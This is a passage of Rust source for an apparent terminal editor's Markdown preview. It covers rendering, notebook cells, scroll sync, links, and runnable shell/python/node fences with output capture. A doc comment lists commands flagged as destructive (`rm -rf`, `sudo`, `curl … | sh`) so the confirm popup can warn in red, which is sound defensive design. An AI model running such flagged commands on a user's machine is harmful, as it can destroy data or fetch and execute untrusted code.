//! Rendered Markdown preview (Cmd/Ctrl+Shift+V): a pure converter from
//! CommonMark text to styled ratatui lines, consumed by the editor's preview
//! view. pulldown-cmark (rustdoc / mdBook's engine) drives the event stream;
//! fenced code blocks route through the same tree-sitter highlighter the
//! editor uses, so a ```rust block in the preview colours exactly like the
//! file would. Paragraph text is emitted unwrapped — the editor renders the
//! lines through a wrapping `Paragraph`, so the preview reflows with the pane.

use pulldown_cmark::{
    Alignment, BlockQuoteKind, CodeBlockKind, Event, HeadingLevel, Options, Parser, Tag, TagEnd,
};
use ratatui::buffer::Buffer;
use ratatui::layout::Rect;
use ratatui::style::{Color, Modifier, Style};
use ratatui::text::{Line, Span};
use ratatui::widgets::{Paragraph, Widget, Wrap};
use unicode_segmentation::UnicodeSegmentation;

use crate::highlight::{
    HiSpan, LangKind, LangRegistry, compute_line_starts, highlight_text, lang_for_fence,
};
use crate::theme::Theme;

const FG: Color = Color::Rgb(0xC0, 0xC5, 0xCE);
const DIM: Color = Color::Rgb(0x60, 0x68, 0x78);
/// Inline code's colour, shared with the welcome card's release notes.
pub const CODE: Color = Color::Rgb(0xD0, 0x87, 0x70);
/// How far a `$$` display block sits in from its paragraph (#1564).
const MATH_INDENT: &str = "    ";
const RULE_COLS: usize = 60;

/// What a document or a tree keeps about the extension program it comes from
/// (#3095).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ViewProgram {
    /// The viewer that opened the file, `<extension id>/<viewer id>`.
    pub key: String,
    /// What was allowed to run when it did: a program that replaced it does not
    /// answer for this view.
    pub approval: String,
    /// The file changed on disk, and nobody has asked for it since.
    pub stale: bool,
    /// The number of the request this view is waiting for.
    pub waiting: Option<u64>,
    /// The folder with a document's pictures.
    pub pictures: Option<std::sync::Arc<PictureFolder>>,
}

/// A folder of croft's own with the pictures of a document. It is deleted with
/// the last view that shows them.
#[derive(Debug, PartialEq, Eq)]
pub struct PictureFolder(std::path::PathBuf);

impl PictureFolder {
    pub fn new(folder: std::path::PathBuf) -> Self {
        Self(folder)
    }

    pub fn path(&self) -> &std::path::Path {
        &self.0
    }
}

impl Drop for PictureFolder {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

/// The editor-held preview state: the built lines, the vertical scroll, and
/// the edit seq the lines were built from (a stale seq rebuilds lazily on the
/// next render, so the preview follows external reloads and live edits).
pub struct MarkdownPreview {
    pub lines: Vec<Line<'static>>,
    pub scroll: u16,
    pub built_seq: u64,
    /// Local images resolved at build (#176): each owns a run of blank
    /// reserved lines in `lines` that the app's overlay paints into.
    pub images: Vec<MdImage>,
    /// Frame truth, written by the editor's render: each image's anchor
    /// as a VISUAL row in the wrapped paragraph (same order as
    /// `images`), the (built_seq, wrap width) the mapping was computed
    /// for, and the text area the paragraph painted into.
    pub anchor_rows: Vec<usize>,
    pub wrap_key: (u64, u16),
    pub last_area: ratatui::layout::Rect,
    /// True when this preview renders a Jupyter notebook (#180): the
    /// stale-rebuild and theme-switch paths dispatch to the notebook
    /// builder instead of the markdown one.
    pub notebook: bool,
    /// Per-cell built-line ranges `(start, end_excl)` inside `lines` when
    /// `notebook` is true (#1048).
    pub notebook_cells: Vec<(usize, usize)>,
    /// Currently selected notebook cell index in command mode (#1048).
    pub notebook_selected: usize,
    /// Active inline cell editor while editing a notebook cell in place (#1048).
    pub notebook_editing: Option<crate::notebook_edit::NotebookCellEditor>,
    /// Armed first `d` of Jupyter's `dd` delete-cell chord in command mode (#1048).
    pub notebook_pending_d: bool,
    /// Notebook cell index to scroll into view once `row_of_line` is populated
    /// by the next frame render (#1048).
    pub notebook_pending_reveal: Option<usize>,
    /// Frame truth, written by the editor's render: one entry per painted
    /// visual row of `last_area`, each holding that row's cell symbols by
    /// SCREEN COLUMN. Per-column (not a joined string) keeps wide glyphs
    /// aligned: a double-width character owns its column and leaves an
    /// empty continuation cell, so a column index always addresses the
    /// right character. The rendered view is a wrapped `Paragraph`, so
    /// these cells are the only faithful record of what the user sees.
    pub rows: Vec<Vec<String>>,
    /// The user's selection over the rendered view, as (row, col) pairs
    /// relative to `last_area`: `anchor` is where the drag started,
    /// `head` where it is now. `None` when nothing is selected.
    pub selection: Option<((u16, u16), (u16, u16))>,
    /// True while a mouse drag is extending `selection`.
    pub dragging: bool,
    /// Runnable fences (#353) and, frame truth like `anchor_rows`, each
    /// one's glyph line as a VISUAL row (same order, same `wrap_key`).
    pub runnables: Vec<MdRunnable>,
    pub run_rows: Vec<usize>,
    /// Set when this preview renders a file of its own, a media card or
    /// what a program read (#181), instead of the text buffer.
    pub doc_path: Option<std::path::PathBuf>,
    /// Set when an extension's program made the document at `doc_path`: the
    /// rebuild paths lay `table_source` out again instead of reading the file.
    pub program: Option<ViewProgram>,
    /// True when `doc_path` names a MEDIA file (#183): the rebuild
    /// dispatch probes headers instead of walking document XML.
    pub media: bool,
    /// Scroll sync (#619): `(source line, built line)` at each block's
    /// start, ascending in both. Empty for views with no Markdown source
    /// (notebooks, documents, media).
    pub source_map: SourceMap,
    /// Frame truth, written by the editor's render: the first VISUAL row of
    /// each built line under the current wrap, so a built line can become a
    /// scroll offset. Cached on `wrap_key` like `anchor_rows`.
    pub row_of_line: Vec<usize>,
    /// A source line the next render should scroll to (#619): set when the
    /// preview opens or a split's source pane scrolls, and resolved once the
    /// wrap width is known.
    pub scroll_to_source: Option<usize>,
    /// Targets for clicks and keyboard navigation (#931).
    pub links: MdLinks,
    /// Open Preview to the Side (#1605): the `(edit_seq, undo_step_id)` of
    /// the source pane this view was last built from, when it shows another
    /// pane's text rather than its own buffer's. `None` = its own buffer.
    pub follows: Option<(u64, u64)>,
    /// The preview content width (`text_area.width`) tables in `lines` were
    /// fitted to (#1056). `None` when built before the pane width was known.
    pub built_width: Option<u16>,
    /// Whether `lines` contains any rendered Markdown table, so pane resizes
    /// only trigger a rebuild when table wrapping can change (#1056).
    pub has_tables: bool,
    /// Markdown source retained for resize-refit when the preview does not
    /// come directly from `Editor::lines` (side previews and docx/media
    /// cards), stored when `has_tables` is true or inline-image capability
    /// may change (#1056, #970).
    pub table_source: Option<String>,
    /// Whether this preview was built with inline-image protocol support
    /// (local images reserving blank rows rather than single-line labelled
    /// placeholders, #970).
    pub built_inline_images: bool,
}

impl MarkdownPreview {
    /// The notebook cell index whose visual rows cover `visual_row` (#1048).
    pub fn notebook_cell_at_row(&self, visual_row: usize) -> Option<usize> {
        if !self.notebook || self.notebook_cells.is_empty() {
            return None;
        }
        let line_row = |line_idx: usize| -> usize {
            self.row_of_line.get(line_idx).copied().unwrap_or(line_idx)
        };
        for (idx, &(start, end)) in self.notebook_cells.iter().enumerate() {
            let r_start = line_row(start);
            let r_end = if end < self.row_of_line.len() {
                self.row_of_line[end]
            } else {
                usize::MAX
            };
            if visual_row >= r_start && visual_row < r_end {
                return Some(idx);
            }
        }
        Some(self.notebook_cells.len().saturating_sub(1))
    }

    /// Screen `(x, y)` of the active inline notebook cell editor's caret (#1048).
    pub fn notebook_caret_screen_pos(&self) -> Option<(u16, u16)> {
        let ed = self.notebook_editing.as_ref()?;
        if !self.notebook || self.last_area.width == 0 || self.last_area.height == 0 {
            return None;
        }
        let built_line = ed.first_edit_line + ed.cursor_row;
        let vis_row = self
            .row_of_line
            .get(built_line)
            .copied()
            .unwrap_or(built_line);
        let scroll = self.scroll as usize;
        if vis_row < scroll {
            return None;
        }
        let dy = vis_row - scroll;
        if dy >= self.last_area.height as usize {
            return None;
        }
        // Prefix `"▌ "` occupies 2 cells before the cell's text.
        let col_offset = (2 + ed
            .caret_width()
            .saturating_sub(ed.left_column(self.last_area.width)))
        .min(self.last_area.width.saturating_sub(1) as usize);
        Some((
            self.last_area.x + col_offset as u16,
            self.last_area.y + dy as u16,
        ))
    }

    /// Scroll the notebook preview so cell `idx`'s header sits inside the
    /// viewport (#1048). If `row_of_line` has not yet been built for the
    /// current preview, defer the reveal until the next render frame computes
    /// wrapped visual rows.
    pub fn scroll_notebook_cell_into_view(&mut self, idx: usize) {
        if self.row_of_line.is_empty() {
            self.notebook_pending_reveal = Some(idx);
            return;
        }
        self.notebook_pending_reveal = None;
        self.reveal_notebook_cell(idx, self.last_area.height as usize, u16::MAX);
    }

    /// Scroll cell `idx`'s visual row into a viewport of `height` rows,
    /// clamping to `max_scroll` (#1048).
    pub fn reveal_notebook_cell(&mut self, idx: usize, height: usize, max_scroll: u16) {
        let Some(&(start, _)) = self.notebook_cells.get(idx) else {
            return;
        };
        let Some(&row) = self.row_of_line.get(start) else {
            return;
        };
        let scroll = self.scroll as usize;
        if row < scroll {
            self.scroll = row.min(usize::from(max_scroll)) as u16;
        } else if height > 0 && row >= scroll + height {
            self.scroll = row.saturating_sub(height / 3).min(usize::from(max_scroll)) as u16;
        }
    }

    /// The visual row showing `source_line`, when the map covers it.
    ///
    /// Interpolated in visual ROWS, not built lines: a wrapped paragraph is
    /// one built line however many source lines and rows it spans, so
    /// interpolating built lines landed past it, and past the last anchor
    /// read a built line number as a row. Clamped to the last line's row.
    pub fn row_for_source_line(&self, source_line: usize) -> Option<usize> {
        row_for_source(&self.source_map, &self.row_of_line, source_line)
    }

    /// The source line under the preview's top row, when the map covers it.
    pub fn source_line_at_top(&self) -> Option<usize> {
        let top = self.scroll as usize;
        let built = self
            .row_of_line
            .partition_point(|&r| r <= top)
            .saturating_sub(1);
        source_line_for_built(&self.source_map, built)
    }

    /// Walk rendered links in document order and wrap in either direction.
    /// Skip empty labels and destinations. A drag selects text, whereas
    /// Tab focuses one complete link, including its styled spans.
    pub fn focus_link(&mut self, backward: bool) -> Option<&str> {
        let links = &self.links.links;
        let n = links.len();
        let start = self
            .links
            .focused
            .unwrap_or(if backward { 0 } else { n.saturating_sub(1) });
        let i = (1..=n)
            .map(|offset| {
                if backward {
                    (start + n - offset) % n
                } else {
                    (start + offset) % n
                }
            })
            .find(|&i| !links[i].dest.trim().is_empty() && !links[i].spans.is_empty())?;
        self.selection = None;
        self.dragging = false;
        self.scroll_to_source = None;
        self.links.focused = Some(i);
        self.links.reveal = true;
        Some(&links[i].dest)
    }

    /// Use the same wrapping as the preview to reveal a link late in a
    /// long paragraph. Counting the prefix through the first word also
    /// handles an entire word moved onto the next row by the wrapper.
    pub fn reveal_focused_link(&mut self, area: Rect, max_scroll: u16) {
        if area.is_empty() || (!self.links.reveal && self.last_area == area) {
            return;
        }
        self.links.reveal = false;
        let Some(&(line, span)) = self
            .links
            .focused
            .and_then(|i| self.links.links.get(i))
            .and_then(|link| link.spans.first())
        else {
            return;
        };
        let Some(&top) = self.row_of_line.get(line) else {
            return;
        };
        let Some(mut prefix) = self.lines.get(line).cloned() else {
            return;
        };
        prefix.spans.truncate(span + 1);
        if let Some(last) = prefix.spans.last_mut()
            && let Some(end) = last.content.find(char::is_whitespace)
        {
            last.content.to_mut().truncate(end);
        }
        let within = Paragraph::new(prefix)
            .wrap(Wrap { trim: false })
            .line_count(area.width);
        let row = top.saturating_add(within.saturating_sub(1));
        let height = usize::from(area.height);
        let scroll = usize::from(self.scroll);
        if row < scroll || row >= scroll + height {
            self.scroll = row.saturating_sub(height / 2).min(usize::from(max_scroll)) as u16;
        }
    }

    /// The link painted at screen `(col, row)` (#931), as an index into
    /// `links.links`.
    pub fn link_at(&self, col: u16, row: u16) -> Option<usize> {
        let area = self.last_area;
        if self.links.links.is_empty() || !area.contains((col, row).into()) {
            return None;
        }
        let (first, skip) = self.view_top();
        let rows = row - area.y + 1;
        let to = (first + skip + usize::from(rows)).min(self.lines.len());
        let area = Rect::new(area.x, area.y, area.width, rows);
        let cells = self.link_cells(first..to, area, skip as u16);
        link_of(cells[(col, row)].fg)
    }

    /// The built line at the top of the view, and how many of its wrapped
    /// rows are scrolled off above it. The paragraph wraps line by line, so
    /// painting from that line, skipping those rows, lays the view out
    /// exactly as painting every line with the preview's scroll does.
    fn view_top(&self) -> (usize, usize) {
        let top = usize::from(self.scroll);
        let first = self
            .row_of_line
            .partition_point(|&r| r <= top)
            .saturating_sub(1);
        (
            first,
            top - self.row_of_line.get(first).copied().unwrap_or(0),
        )
    }

    /// The view as the preview paints it while the pointer rests on link `i`
    /// (#1939): the built lines that fill `height` rows from the top of the
    /// view, with that link lifted to `bg`, and the rows to scroll past.
    /// Only the lines on screen are copied, however long the document, and
    /// only styles change, so they wrap exactly as the unlifted ones do.
    pub fn view_with_hovered_link(
        &self,
        i: usize,
        bg: Color,
        height: u16,
    ) -> (Vec<Line<'static>>, u16) {
        let (first, skip) = self.view_top();
        let to = (first + skip + usize::from(height)).min(self.lines.len());
        let mut lines = self.lines.get(first..to).unwrap_or_default().to_vec();
        for &(line, span) in self.links.links.get(i).map_or(&[][..], |l| &l.spans) {
            let s = line
                .checked_sub(first)
                .and_then(|l| lines.get_mut(l)?.spans.get_mut(span));
            if let Some(s) = s {
                s.style = s.style.bg(bg);
            }
        }
        (lines, skip as u16)
    }

    /// Built lines `range` painted into `area` as the preview paints them,
    /// each link's spans coloured with its index: the paragraph's own wrap
    /// places the text, so a cell names the link drawn there exactly.
    fn link_cells(&self, range: std::ops::Range<usize>, area: Rect, scroll: u16) -> Buffer {
        let from = range.start;
        let raw = |l: &Line<'static>| Line::from_iter(l.spans.iter().map(|s| s.content.clone()));
        let lines = self.lines.get(range).unwrap_or_default();
        let mut shadow: Vec<Line> = lines.iter().map(raw).collect();
        for (i, link) in self.links.links.iter().enumerate() {
            let fg = Color::Rgb((i >> 16) as u8, (i >> 8) as u8, i as u8);
            for &(line, span) in &link.spans {
                let s = line
                    .checked_sub(from)
                    .and_then(|l| shadow.get_mut(l)?.spans.get_mut(span));
                if let Some(s) = s {
                    s.style.fg = Some(fg);
                }
            }
        }
        let mut cells = Buffer::empty(area);
        Paragraph::new(shadow)
            .wrap(Wrap { trim: false })
            .scroll((scroll, 0))
            .render(area, &mut cells);
        cells
    }

    /// Scroll to the heading a `#fragment` names (#931), matched the way
    /// GitHub writes the anchor. False when no heading has that slug.
    pub fn scroll_to_heading(&mut self, fragment: &str) -> bool {
        let decoded = crate::shell_integration::percent_decode(fragment.as_bytes());
        let want = String::from_utf8_lossy(&decoded).to_lowercase();
        let Some(&(_, line)) = self.links.headings.iter().find(|(s, _)| *s == want) else {
            return false;
        };
        self.scroll_to_source = Some(line);
        true
    }
}

/// Interpolate along `map` from `from` (key `a`) to `to` (key `b`): exact at
/// an anchor, linear between two, clamped past the ends. Linear is right
/// for the long stretches the anchors skip, a code block or a wrapped
/// paragraph, where source and output advance together.
fn interpolate(map: &[(usize, usize)], x: usize, forward: bool) -> Option<usize> {
    let key = |p: &(usize, usize)| if forward { p.0 } else { p.1 };
    let val = |p: &(usize, usize)| if forward { p.1 } else { p.0 };
    let first = map.first()?;
    let i = map.partition_point(|p| key(p) <= x);
    if i == 0 {
        return Some(val(first));
    }
    let lo = &map[i - 1];
    let Some(hi) = map.get(i) else {
        return Some(val(lo) + (x - key(lo)));
    };
    let span = key(hi) - key(lo);
    if span == 0 {
        return Some(val(lo));
    }
    let out_span = val(hi).saturating_sub(val(lo));
    Some(val(lo) + (x - key(lo)) * out_span / span)
}

/// The visual row showing `source_line`, given each built line's first row.
fn row_for_source(
    map: &[(usize, usize)],
    row_of_line: &[usize],
    source_line: usize,
) -> Option<usize> {
    let Some(&last) = row_of_line.last() else {
        return built_line_for_source(map, source_line);
    };
    let rows: SourceMap = map
        .iter()
        .map(|&(src, built)| (src, row_of_line.get(built).copied().unwrap_or(last)))
        .collect();
    Some(interpolate(&rows, source_line, true)?.min(last))
}

/// `(source line, built line)` anchors, one per block start (#619).
pub type SourceMap = Vec<(usize, usize)>;

/// The built line that renders `source_line` (#619).
pub fn built_line_for_source(map: &[(usize, usize)], source_line: usize) -> Option<usize> {
    interpolate(map, source_line, true)
}

/// The source line a built line came from (#619).
pub fn source_line_for_built(map: &[(usize, usize)], built_line: usize) -> Option<usize> {
    interpolate(map, built_line, false)
}

/// One runnable fenced block in a rendered preview (#353): a shell (or,
/// when the interpreter is on PATH, python/node) fence wearing a play
/// glyph on its first line. Clicking the glyph types the block into a
/// pane named after the document and block number.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct MdRunnable {
    /// Index of the block's first rendered line (the one with the glyph).
    pub first_line: usize,
    /// The fence's SOURCE lines, `[start, end)`, opener and closer
    /// included: what `Cmd+Enter` uses to find the block under the caret,
    /// from the parser's own offsets rather than a second fence scanner.
    pub lines: (usize, usize),
    /// What the block runs: its text as written, or for a shell-session
    /// transcript its commands without their prompts (#1473).
    pub code: String,
    /// The interpreter: `sh` (typed at the shell as-is), `python3` or `node`
    /// (fed through a heredoc).
    pub interpreter: &'static str,
    /// The block looks destructive (`rm -rf`, `sudo`, `curl … | sh`, a
    /// redirect, …) or the fence said `{confirm}`: the confirm popup says
    /// so in red. Every block confirms; this only changes the wording.
    pub destructive: bool,
    /// `{cwd=root}` runs in the workspace root instead of the document's
    /// directory. The only `cwd=` value honoured.
    pub cwd_root: bool,
    /// `{persist}` writes the captured output back into the SOURCE file as a
    /// following fence, replacing the previous one (#354). Without it a
    /// capture lives in memory for the session and the document is never
    /// touched, which is the default because a preview action writing to the
    /// user's file is a bigger promise than running a command in a pane.
    pub persist: bool,
    /// `{timeout=N}` stops the CAPTURE after N seconds, never the process.
    /// A long-running block keeps running in its pane; croft just stops
    /// waiting to describe it. `None` means wait for the shell to say the
    /// command finished.
    ///
    /// `{timeout=0}` is honoured as written: the wait ends on the first
    /// tick and the box says croft stopped waiting. Deliberately not
    /// special-cased into "no timeout", because silently ignoring a value
    /// the author wrote is worse than doing the odd thing they asked for,
    /// and the box makes the outcome legible either way.
    pub capture_timeout: Option<u64>,
    /// A notebook code cell (#355): its index in the notebook's `cells`.
    /// It runs in the notebook's kernel, not in a pane, so the other
    /// fields above do not apply to it.
    pub kernel_cell: Option<usize>,
}

/// The play glyph a runnable fence wears in place of its first bar.
pub const RUN_GLYPH: &str = "\u{25b7} ";

/// Interpreter for a fence info string, or None when the block is not
/// runnable: not a shell/python/node fence, `{run=false}`, or an
/// interpreter that is not installed (looked up once per process).
pub fn runnable_interpreter(info: &str) -> Option<&'static str> {
    let (lang, attrs) = split_info(info);
    if attrs.iter().any(|a| *a == "run=false" || *a == "run=no") {
        return None;
    }
    match lang.to_ascii_lowercase().as_str() {
        "sh" | "bash" | "zsh" | "fish" | "shell" => Some("sh"),
        // Shell-session transcripts: only their prompt lines run (#1473).
        "console" | "shell-session" | "sh-session" | "shellsession" | "bash-session" => Some("sh"),
        "python" | "py" | "python3" => interpreter_on_path("python3").then_some("python3"),
        "node" | "javascript" | "js" => interpreter_on_path("node").then_some("node"),
        _ => None,
    }
}

/// What a runnable fence types (#1473). A shell-session transcript, a
/// `console` / `shell-session` fence or a shell fence that opens with a
/// `$ ` prompt (which no script does), runs its prompt lines without the
/// prompt; its sample output never runs. Any other fence runs as written.
/// None for a transcript with no command in it: it is all output.
pub fn fence_code(info: &str, text: &str) -> Option<String> {
    let (lang, _) = split_info(info);
    let lang = lang.to_ascii_lowercase();
    let declared = matches!(
        lang.as_str(),
        "console" | "shell-session" | "sh-session" | "shellsession" | "bash-session"
    );
    let shell = matches!(lang.as_str(), "sh" | "bash" | "zsh" | "fish" | "shell");
    let opens_with_prompt = text
        .lines()
        .find(|l| !l.trim().is_empty())
        .is_some_and(|l| prompt_command(l, false).is_some());
    if !declared && !(shell && opens_with_prompt) {
        return Some(text.to_string());
    }
    // `# ` is a root prompt only where the fence says it is a transcript:
    // in a shell fence it is a comment. Beside `$ ` prompts it is a comment
    // too (`# or, for a release build`): typing it would run its words, and
    // a quote it opens would swallow the commands after it.
    let root = declared && !text.lines().any(|l| prompt_command(l, false).is_some());
    let commands = transcript_commands(text, root);
    (!commands.trim().is_empty()).then_some(commands)
}

/// The command on a transcript's prompt line: `$ cmd`, or `# cmd` for a
/// root prompt when `root` allows it. A bare prompt is an empty command.
fn prompt_command(line: &str, root: bool) -> Option<&str> {
    let line = line.trim_end();
    if line == "$" || (root && line == "#") {
        return Some("");
    }
    line.strip_prefix("$ ")
        .or_else(|| root.then(|| line.strip_prefix("# ")).flatten())
}

/// A line under the shell's continuation prompt (PS2, `> `): its text.
fn ps2_body(line: &str) -> Option<&str> {
    line.strip_prefix("> ")
        .or_else(|| (line.trim_end() == ">").then_some(""))
}

/// The commands of a shell-session transcript, one per line, prompts
/// stripped. A command whose line leaves it open (a trailing `\`, `|`,
/// `&&`, an unclosed quote, a heredoc) takes the lines that continue it,
/// with or without their `> `. Every other line is output, dropped: a
/// `> ` line after a finished command is output too (npm prints
/// `> pkg@1.0.0 build`).
fn transcript_commands(text: &str, root: bool) -> String {
    let mut out = String::new();
    // The command read so far, while one is being read.
    let mut command: Option<String> = None;
    // The heredoc the command opened, while its body is being read.
    let mut heredoc: Option<Heredoc> = None;
    for line in text.lines() {
        if let Some(doc) = &heredoc {
            // Every line up to the delimiter is the heredoc's body, with
            // or without its `> `.
            let body = ps2_body(line).unwrap_or(line);
            out.push_str(body);
            out.push('\n');
            if doc.ends_at(body) {
                heredoc = None;
            }
            continue;
        }
        if let Some(sofar) = command.as_mut() {
            if command_is_open(sofar) {
                let body = ps2_body(line).unwrap_or(line);
                sofar.push('\n');
                let from = sofar.len();
                sofar.push_str(body);
                out.push_str(body);
                out.push('\n');
                // Read in the whole command's context: a `<<` inside a
                // quote opened on an earlier line opens nothing.
                heredoc = heredoc_word(sofar, from);
                continue;
            }
            command = None;
        }
        if let Some(cmd) = prompt_command(line, root).filter(|c| !c.trim().is_empty()) {
            out.push_str(cmd);
            out.push('\n');
            heredoc = heredoc_word(cmd, 0);
            command = Some(cmd.to_string());
        }
    }
    out
}

/// The command does not end where its line does: a trailing `\`, `|`,
/// `||` or `&&`, or a quote still open. A `#` comment does not count.
fn command_is_open(cmd: &str) -> bool {
    let (mut single, mut double, mut escaped) = (false, false, false);
    let mut word_start = true;
    let mut end = cmd.len();
    for (i, c) in cmd.char_indices() {
        if escaped {
            escaped = false;
            word_start = false;
            continue;
        }
        match c {
            '\\' if !single => escaped = true,
            '\'' if !double => single = !single,
            '"' if !single => double = !double,
            '#' if !single && !double && word_start => {
                end = i;
                break;
            }
            _ => {}
        }
        word_start = c.is_whitespace();
    }
    let tail = cmd[..end].trim_end();
    escaped || single || double || tail.ends_with('|') || tail.ends_with("&&")
}

/// A heredoc a command opened: the word that ends it, and whether `<<-`
/// lets that word be indented with tabs.
struct Heredoc {
    word: String,
    tabs: bool,
}

impl Heredoc {
    /// This body line is the one that closes the heredoc.
    fn ends_at(&self, line: &str) -> bool {
        let line = if self.tabs {
            line.trim_start_matches('\t')
        } else {
            line
        };
        line.trim_end() == self.word
    }
}

/// The heredoc a command opens (`<<EOF`, `<<-'EOF'`) at or after byte
/// `from`, or None. Only a `<<` the shell would read counts: not one
/// quoted, escaped or in a `#` comment, and not a here-string (`<<<`).
fn heredoc_word(line: &str, from: usize) -> Option<Heredoc> {
    let b = line.as_bytes();
    let (mut single, mut double) = (false, false);
    let mut word_start = true;
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        if single {
            single = c != b'\'';
            i += 1;
            word_start = false;
            continue;
        }
        match c {
            b'\\' => {
                // The next character is literal, `<` included.
                i += 2;
                word_start = false;
                continue;
            }
            b'\'' if !double => single = true,
            b'"' => double = !double,
            // A comment runs to the end of its line.
            b'#' if !double && word_start => {
                while i < b.len() && b[i] != b'\n' {
                    i += 1;
                }
                continue;
            }
            b'<' if !double && b.get(i + 1) == Some(&b'<') => {
                if b.get(i + 2) == Some(&b'<') {
                    // A here-string: skip all of `<<<`.
                    i += 3;
                    word_start = false;
                    continue;
                }
                if i >= from {
                    return heredoc_at(&line[i + 2..]);
                }
                i += 2;
                word_start = false;
                continue;
            }
            _ => {}
        }
        word_start = c.is_ascii_whitespace() || matches!(c, b';' | b'&' | b'|' | b'(');
        i += 1;
    }
    None
}

/// The heredoc whose operator `<<` came just before `rest`.
fn heredoc_at(rest: &str) -> Option<Heredoc> {
    let tabs = rest.starts_with('-');
    let rest = rest.strip_prefix('-').unwrap_or(rest).trim_start();
    let word: String = match rest.chars().next()? {
        q @ ('\'' | '"') => rest[1..].chars().take_while(|&c| c != q).collect(),
        _ => rest
            .trim_start_matches('\\')
            .chars()
            .take_while(|c| c.is_alphanumeric() || *c == '_')
            .collect(),
    };
    (!word.is_empty()).then_some(Heredoc { word, tabs })
}

/// One captured run of a fence, shown under it in the preview.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct BlockOutput {
    /// The command's output as the pane printed it, escapes included so the
    /// preview can colour it through the same `ansi_text` path the log view
    /// uses. Empty when the command printed nothing.
    pub text: String,
    /// The shell's exit code, `None` when it did not report one.
    pub exit: Option<i32>,
    /// The capture gave up before the shell said the command had finished
    /// (`{timeout=N}`). The process is still running; only the wait stopped.
    pub timed_out: bool,
}

/// Captured runs keyed by the fence opener's source line (#354).
pub type BlockOutputs = std::collections::HashMap<usize, BlockOutput>;

/// Rows of captured output shown under a fence before it is cut short.
///
/// The box is a summary, not a pager: the pane it ran in still holds the
/// whole thing, and the footer says so. Twelve keeps a long build from
/// pushing the rest of the document off screen.
const OUTPUT_ROWS: usize = 12;

/// Colour one line of captured output through the same `ansi_text` path the
/// log view uses, so a block's output looks in the preview exactly as it
/// looked in the pane.
fn output_spans(
    raw: &str,
    style: &mut crate::ansi_text::AnsiStyle,
    theme: Theme,
) -> Vec<Span<'static>> {
    let parsed = crate::ansi_text::parse_line(raw, style);
    if parsed.spans.is_empty() {
        return vec![Span::styled(
            parsed.text,
            Style::default().fg(theme.ui(Color::Rgb(0x9a, 0x9a, 0x9a))),
        )];
    }
    parsed
        .spans
        .iter()
        .map(|sp| {
            let mut st = Style::default();
            if let Some(c) = sp.style.fg {
                st = st.fg(crate::ansi_text::ansi_color_to_tui(c, theme));
            }
            if let Some(c) = sp.style.bg {
                st = st.bg(crate::ansi_text::ansi_color_to_tui(c, theme));
            }
            if sp.style.bold {
                st = st.add_modifier(Modifier::BOLD);
            }
            Span::styled(parsed.text[sp.start..sp.end].to_string(), st)
        })
        .collect()
}

/// Marks a fence croft wrote, so a later run replaces it instead of
/// stacking a second one. An ordinary HTML comment, so it renders as
/// nothing in every Markdown viewer including this one.
pub const OUTPUT_MARKER: &str = "<!-- croft:output -->";

/// A fence opener's delimiter and run length, or `None` when the line does
/// not open one. `~~~` and ``` ``` ``` are both openers; which one it is
/// matters, because a fence is closed only by its own delimiter.
fn fence_open(line: &str) -> Option<(char, usize)> {
    let t = line.trim_start();
    let d = t.chars().next().filter(|&c| c == '`' || c == '~')?;
    let n = t.chars().take_while(|&c| c == d).count();
    (n >= 3).then_some((d, n))
}

/// Whether `line` closes a fence opened with `delim` at `width`.
///
/// CommonMark: a closer is the SAME character, at least as long as its
/// opener, and carries nothing else. All three conditions matter here - the
/// delimiter because a `~~~` inside a backtick block is content, and the
/// length because croft widens its own output fence past any backtick run
/// the capture contains.
fn closes_fence(line: &str, delim: char, width: usize) -> bool {
    let t = line.trim();
    t.len() >= width && t.chars().all(|c| c == delim)
}

/// Put `output` into `text` as the output fence for the block whose opener
/// is at `block_line` (#354), replacing a previous one if it is there.
///
/// Returns `None` when `block_line` does not name a fence opener, which is
/// how a document edited since the block ran is refused rather than
/// rewritten at a line that now means something else. That check is the
/// whole safety story for a preview action that writes to the user's file:
/// the block's line number is only meaningful against the text that
/// produced it.
///
/// Exactly one output fence per block, and no other fence is touched. The
/// search starts at the block's own closer and accepts only an immediately
/// following marker + fence pair, so a hand-written fence below the block
/// is left alone.
pub fn replace_output_fence(text: &str, block_line: usize, output: &str) -> Option<String> {
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let opener = lines.get(block_line)?;
    // EITHER delimiter opens a fence. A `~~~` block is as runnable as a
    // backtick one (the renderer never distinguished them), so refusing it
    // here reported "the document changed" about a line that is a perfectly
    // good fence opener - a false claim, not merely a missed feature.
    let (delim, width) = fence_open(opener)?;
    // The block's closer must match the delimiter that OPENED it. Accepting
    // either meant a `~~~` line inside a backtick block - a runbook that
    // heredocs a tilde-fenced snippet - was read as that block's closer, and
    // the output fence was then injected into the middle of the script.
    let close = (block_line + 1..lines.len()).find(|&i| closes_fence(lines[i], delim, width))?;
    let mut after = close + 1;
    // Skip one blank line, then take a marked pair if it is there.
    let blank = lines.get(after).is_some_and(|l| l.trim().is_empty());
    let probe = if blank { after + 1 } else { after };
    if lines.get(probe).is_some_and(|l| l.trim() == OUTPUT_MARKER)
        // The closer must be AT LEAST AS WIDE as croft's opener. The output
        // may itself contain a bare ``` (a command that printed Markdown),
        // and taking the first closer of any width would end the fence
        // inside the capture and leave its tail loose in the document.
        && let Some((odelim, owidth)) = lines.get(probe + 1).and_then(|l| fence_open(l))
        && let Some(end) = (probe + 2..lines.len())
            .find(|&i| closes_fence(lines[i], odelim, owidth))
    {
        after = end + 1;
    }
    // The fence must be LONGER than any backtick run the output contains,
    // or a command that prints ``` closes its own fence and the rest of the
    // capture becomes prose. CommonMark allows any run of three or more, and
    // a closer must be at least as long as its opener, so counting the
    // longest run in the output and going one better is sufficient.
    let longest = output
        .lines()
        .map(|l| l.trim().chars().take_while(|&c| c == delim).count())
        .max()
        .unwrap_or(0);
    // Wider than anything the capture contains AND at least as wide as the
    // block's own fence, in the block's own delimiter.
    let fence: String = std::iter::repeat_n(delim, longest.max(width - 1).max(2) + 1).collect();
    // Match the document's own line ending. `split_inclusive('\n')` keeps
    // the `\r`, so a CRLF file would otherwise get LF lines spliced into it
    // and end up mixed - which git, diffs and editors all notice.
    let nl = if lines.get(close).is_some_and(|l| l.ends_with("\r\n")) {
        "\r\n"
    } else {
        "\n"
    };
    let mut out = String::with_capacity(text.len() + output.len() + 64);
